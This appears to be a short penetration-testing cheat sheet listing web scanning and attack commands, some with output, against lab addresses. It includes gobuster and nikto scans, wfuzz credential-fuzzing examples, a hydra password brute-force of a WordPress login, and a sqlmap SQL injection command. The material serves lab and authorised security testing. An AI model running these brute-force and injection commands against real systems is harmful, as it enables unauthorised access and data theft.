# gobuster

```
root@kali:/var/www/html# gobuster -u http://10.11.1.49/ -w /usr/share/golismero/wordlist/fuzzdb/Discovery/PredictableRes/CMS/drupal_plugins.fuzz.txt -s '200,204,301,302,307,403,500' -e

Gobuster v1.1                OJ Reeves (@TheColonial)
=====================================================
[+] Mode         : dir
[+] Url/Domain   : http://10.11.1.49/
[+] Threads      : 10
[+] Wordlist     : /usr/share/golismero/wordlist/fuzzdb/Discovery/PredictableRes/CMS/drupal_plugins.fuzz.txt
[+] Status codes : 403,500,200,204,301,302,307
[+] Expanded     : true
=====================================================
http://10.11.1.49/modules/aggregator/ (Status: 403)
<snip>
```
# nikto
```
root@kali:# nikto +host 10.11.1.49
- Nikto v2.1.6
---------------------------------------------------------------------------
+ Target IP:          10.11.1.49
+ Target Hostname:    10.11.1.49
+ Target Port:        80
+ Start Time:         2016-08-16 17:38:41 (GMT-4)
---------------------------------------------------------------------------
```

# wfuzz
```
Examples: - wfuzz.py -c -z file,users.txt -z file,pass.txt --sc 200 http://www.site.com/log.asp?user=FUZZ&pass=FUZ2Z
	  - wfuzz.py -c -z range,1-10 --hc=BBB http://www.site.com/FUZZ{something not there}
	  - wfuzz.py --script=robots -z list,robots.txt http://www.webscantest.com/FUZZ
```

# wpscan (wordpress)
```
wpscan -u <IP>
```

# hydra
```
hydra -l admin -P /usr/share/wordlists/rockyou.txt <IP_ADDRESS> http-post-form "/wp-login.php:log=^USER^&pwd=^PASS^&submit=Submit:Incorrect"
```

# sqlmap
```
sqlmap -v 3 -u 'http://192.168.1.105/dev/select.php?id=' -p id - -dbms=mysql --technique=B
```